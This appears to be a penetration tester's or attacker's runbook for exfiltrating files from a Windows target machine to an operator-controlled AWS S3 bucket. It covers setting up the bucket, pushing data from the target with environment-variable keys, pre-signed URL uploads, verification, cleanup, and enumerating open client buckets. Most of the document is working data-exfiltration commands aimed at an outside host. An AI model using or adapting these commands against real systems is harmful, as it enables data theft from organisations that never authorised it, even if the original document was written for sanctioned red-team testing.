# AWS S3 exfil

Same shape as Azure. Needs YOUR OWN bucket/account (not created yet — do portal/IAM first).
Tools on this VPS: aws-cli v2 (/usr/local/bin/aws), open-bucket recon: /root/tools/Bucket-Enum/bucket-enum.sh

## 0. Pre-req (our account, once) — create bucket + an IAM user with s3:PutObject
    aws configure                      # stores keys in ~/.aws/credentials (our box only)
    aws s3 mb s3://exfil-test-<unique>

## 1. Push from target (Windows, no login) — keys via env, NOT `aws configure`
    set AWS_ACCESS_KEY_ID=AKIA...
    set AWS_SECRET_ACCESS_KEY=****
    set AWS_DEFAULT_REGION=us-east-1
    aws s3 cp C:\path\file.txt s3://exfil-test-<unique>/file.txt

## 2. Pre-signed URL route (no keys on target — closest analogue to the Azure SAS)
Generate on VPS:
    aws s3 presign s3://exfil-test-<unique>/file.txt --expires-in 3600
For an UPLOAD presigned URL (PUT), use the SDK/py — simplest from target with any HTTP PUT tool.

## 3. Verify
    aws s3 ls s3://exfil-test-<unique>/
    aws s3 cp s3://exfil-test-<unique>/file.txt /tmp/check && sha256sum /tmp/check

## 4. Cleanup
    aws s3 rb s3://exfil-test-<unique> --force
    # then delete/disable the IAM user in the console

## Recon bonus (defensive/assumption testing on client buckets)
    /root/tools/Bucket-Enum/bucket-enum.sh <client-bucket-name>   # --no-sign-request listing of open buckets

STATUS: not yet run — no AWS bucket created. Template only until infra exists.
